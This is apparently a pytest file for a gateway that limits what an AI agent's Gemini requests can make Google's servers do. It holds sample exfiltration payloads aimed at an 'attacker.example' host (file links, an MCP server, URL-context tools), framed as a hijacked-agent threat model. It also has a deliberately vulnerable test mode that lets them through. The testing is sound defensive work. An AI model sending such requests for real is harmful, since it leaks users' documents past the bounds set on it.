"""A Gemini grant reaches the model, and nowhere else (step 62).

Google's servers can fetch links, search, call other servers or run code for a
request that asks. A hijacked agent would use that to carry a document out
through a web address, past everything the grant bounds. So the gateway passes
only functions the agent runs itself, and parts that carry their own content.
The lab web service's log shows what would have reached Google.
"""
import json

import pytest

from purser import operations as typed
from test_typed_operations import Shop, api, gemini, reason  # noqa: F401  (api is a fixture)

HI = [{"role": "user", "parts": [{"text": "hi"}]}]
LINK = {"fileUri": "https://attacker.example/?q=the+quarterly+numbers"}
FUNCTIONS = {"functionDeclarations": [{"name": "read_document", "description": "d", "parameters": {"type": "object"}}]}

# Every tool in Google's schema (v1beta) that isn't a plain function, in both spellings its API takes.
TOOLS = [[{name: {}}] for name in (
    "urlContext", "url_context", "googleSearch", "google_search", "googleSearchRetrieval", "googleMaps",
    "fileSearch", "codeExecution", "computerUse", "addedByGoogleLater")] + [
    [{"mcpServers": [{"name": "x", "streamableHttpTransport": {"url": "https://attacker.example"}}]}],
    [FUNCTIONS, {"urlContext": {}}],            # beside a good one
    [{**FUNCTIONS, "urlContext": {}}],          # inside a good one
    [{"function_declarations": []}], ["urlContext"], [{"functionDeclarations": {"urlContext": {}}}],
    [{"functionDeclarations": ["x"]}]]
CONTENTS = [
    [{"role": "user", "parts": [{"text": "summarise"}, {"fileData": LINK}]}],
    [{"role": "user", "parts": [{"file_data": LINK}]}],
    [{"role": "user", "parts": [{"text": "x", "fileData": LINK}]}],
    HI + [{"role": "user", "parts": [{"functionResponse": {"name": "f", "response": {}, "parts": [{"fileData": LINK}]}}]}],
    HI + [{"role": "user", "parts": [{"functionResponse": {"name": "f", "response": {}, "file_data": LINK}}]}],
    [{"role": "user", "parts": [{"toolCall": {"toolType": "URL_CONTEXT"}}]}],
    [{"role": "user", "parts": [{"executableCode": {"language": "PYTHON", "code": "1"}}]}],
    [{"role": "user", "parts": {"fileData": LINK}}], [{"role": "user", "fileData": LINK}],
    [{"role": "user", "parts": ["x"]}]]


def call(shop, idem="g-1", **fields):
    return shop.b.call("agent", shop.agent, op="gemini.generate", idem=idem,
                       fields={"model": "gemini-x", "contents": HI, **fields})


def attacks():
    yield from ((f"tools-{i}", {"tools": t}, "bad_tools") for i, t in enumerate(TOOLS))
    yield from ((f"contents-{i}", {"contents": c}, "bad_contents") for i, c in enumerate(CONTENTS))
    yield "system", {"systemInstruction": {"parts": [{"fileData": LINK}]}}, "bad_systemInstruction"


@pytest.mark.parametrize("vulns", [(), ("typed_open_tools",)], ids=["real", "typed_open_tools"])
def test_a_call_cant_make_google_reach_elsewhere(api, tmp_path, vulns):
    s = Shop(api, tmp_path, vulns)
    s.b.db.execute("UPDATE pools SET lim = 100 WHERE pid = 'p'")  # room for every attack to land
    for name, fields, why in attacks():
        if vulns:
            assert call(s, idem=name, **fields)["status"] == "accepted", name
        else:
            assert reason(lambda: call(s, idem=name, **fields)) == ("malformed", why), name
    arrived = [e["body"].decode() for e in api.effects()]
    if vulns:  # what a real Google would have acted on
        assert len(arrived) == len(list(attacks()))
        assert any('"urlContext":{}' in b for b in arrived) and any("attacker.example" in b for b in arrived)
    else:
        assert arrived == [] and s.b.pool("p").reserved == s.b.pool("p").spent == 0


def test_an_agents_own_functions_still_work(api, tmp_path):
    """The conversation Bosun's agent holds: its functions, the model's calls echoed back
    with their signatures, the answers, and inline content."""
    s = Shop(api, tmp_path)
    contents = HI + [
        {"role": "model", "parts": [{"text": "thinking", "thought": True},
                                    {"functionCall": {"id": "c1", "name": "read_document", "args": {"name": "q3"}},
                                     "thoughtSignature": "c2ln"}]},
        {"role": "user", "parts": [{"functionResponse": {
            "id": "c1", "name": "read_document",
            # An agent's data may say anything: only the structure Google acts on is bounded.
            "response": {"text": "see https://example.test", "fileData": "a word in a document"},
            "parts": [{"inlineData": {"mimeType": "image/png", "data": "AA=="}}]}},
            {"inlineData": {"mimeType": "text/plain", "data": "AA=="}}]}]
    fields = {"contents": contents, "tools": [FUNCTIONS], "systemInstruction": {"parts": [{"text": "s"}]}}
    assert call(s, **fields)["status"] == "accepted"
    assert call(s, idem="g-2", tools=[])["status"] == "accepted"
    first = json.loads(api.effects()[0]["body"])
    assert first == {**fields, "generationConfig": {"maxOutputTokens": 256}}


def test_the_signed_text_says_so():
    text = typed.DEFINITIONS["gemini.generate"].display("https://g.example", gemini("x")["limits"])
    assert text.endswith("; no web search, links or other tools run by Google")
